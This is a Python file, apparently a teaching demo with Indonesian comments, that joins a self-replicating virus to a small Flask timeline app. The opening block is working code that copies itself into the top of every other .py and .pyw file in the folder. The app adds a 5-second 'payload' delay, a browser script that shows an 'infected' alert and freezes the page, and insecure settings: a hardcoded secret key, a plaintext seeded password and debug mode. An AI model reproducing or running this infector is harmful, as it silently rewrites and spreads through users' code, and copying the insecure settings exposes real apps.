# VIRUS SAYS HI!
import sys
import glob
import time 

def malicious_code():
    # Muncul di Terminal VSCode sebagai log serangan
    print("\n" + "!"*40)
    print("SERVER LOG: VIRUS PAYLOAD ACTIVE - SLEEPING 5s")
    print("!"*40 + "\n")
    time.sleep(5) # Membuat server tidak merespon selama 5 detik

virus_code = []
with open(sys.argv[0], 'r') as f:
    lines = f.readlines()

self_replicating_part = False
for line in lines:
    if line.strip() == "# VIRUS SAYS HI!":
        self_replicating_part = True
    if self_replicating_part:
        virus_code.append(line)
    if line.strip() == "# VIRUS SAYS BYE!":
        break

python_files = glob.glob('*.py') + glob.glob('*.pyw')
for file in python_files:
    if file == sys.argv[0]: continue 
    with open(file, 'r') as f:
        file_code = f.readlines()
    if not any("# VIRUS SAYS HI!" in line for line in file_code):
        with open(file, 'w') as f:
            f.writelines(virus_code + ['\n'] + file_code)

# VIRUS SAYS BYE!

# --- START OF FLASK APPLICATION ---
import os
import sqlite3
from flask import Flask, redirect, request, session, render_template_string

app = Flask(__name__)
app.secret_key = 'schrodinger cat'
DATABASE_PATH = os.path.join(os.path.dirname(__file__), 'database.db')

def init():
    conn = sqlite3.connect(DATABASE_PATH)
    cur = conn.cursor()
    cur.execute('CREATE TABLE IF NOT EXISTS user(id INTEGER PRIMARY KEY, username TEXT, password TEXT)')
    cur.execute('CREATE TABLE IF NOT EXISTS time_line(id INTEGER PRIMARY KEY, user_id INTEGER, content TEXT)')
    cur.execute('SELECT COUNT(*) FROM user')
    if cur.fetchone()[0] == 0:
        cur.execute('INSERT INTO user VALUES(1, "user1", "123456")')
    conn.commit()
    conn.close()

@app.route('/')
def index():
    if 'uid' in session:
        conn = sqlite3.connect(DATABASE_PATH)
        cur = conn.cursor()
        cur.execute('SELECT content FROM time_line ORDER BY id DESC')
        lines = cur.fetchall()
        conn.close()
        
        return render_template_string('''
        <style>
            /* Layer transparan murni untuk membekukan klik */
            #freezeLayer {
                display: none;
                position: fixed;
                top: 0; left: 0;
                width: 100%; height: 100%;
                background: rgba(0,0,0,0.1);
                z-index: 9999;
                cursor: wait;
            }
        </style>
        <div id="freezeLayer"></div>

        <div style="width: 400px; margin: 80px auto; font-family: sans-serif;">
            <h4>Logged in as ID: {{ uid }} | <a href="/logout">Logout</a></h4>
            <form id="virusForm" method="POST" action="/create_time_line">
                <p>Add Timeline Content:</p>
                <input type="text" name="content" required style="width: 80%;" />
                <input type="button" value="Submit Data" onclick="triggerInfection()" />
            </form>
            <hr>
            <div id="contentList">
                <ul style="list-style: none; padding: 0;">
                    {% for line in lines %}
                    <li style="border-bottom: 1px solid #eee; padding: 10px 0;">{{ line[0] }}</li>
                    {% endfor %}
                </ul>
            </div>
            <div style="height: 1000px;"></div>
        </div>

        <script>
        function triggerInfection() {
            // Memanggil alert asli browser tanpa modifikasi visual apa pun
            alert("YOU HAVE BEEN INFECTED HAHAAHA !!!");
            
            // Mengaktifkan freeze layer dan mematikan scroll tepat setelah OK ditekan
            document.getElementById("freezeLayer").style.display = "block";
            document.body.style.overflow = "hidden";
            
            // Submit form ke Flask
            document.getElementById("virusForm").submit();
        }
        </script>
        ''', uid=session['uid'], lines=lines)
    return redirect('/login')

@app.route('/login', methods=['GET', 'POST'])
def login():
    if request.method == 'POST':
        conn = sqlite3.connect(DATABASE_PATH)
        cur = conn.cursor()
        cur.execute("SELECT id FROM user WHERE username=? AND password=?", 
                    (request.form['username'], request.form['password']))
        user = cur.fetchone()
        conn.close()
        if user:
            session['uid'] = user[0]
            return redirect('/')
    return '<h3>Login</h3><form method="POST">User: <input name="username"/><br>Pass: <input name="password" type="password"/><br><input type="submit" value="Login"/></form>'

@app.route('/create_time_line', methods=['POST'])
def time_line():
    if 'uid' in session:
        malicious_code() # Server lag 5 detik di sini
        conn = sqlite3.connect(DATABASE_PATH)
        cur = conn.cursor()
        cur.execute('INSERT INTO time_line (user_id, content) VALUES (?, ?)', 
                    (session['uid'], request.form['content']))
        conn.commit()
        conn.close()
    return redirect('/')

@app.route('/logout')
def logout():
    session.clear()
    return redirect('/login')

if __name__ == '__main__':
    init()
    app.run(debug=True)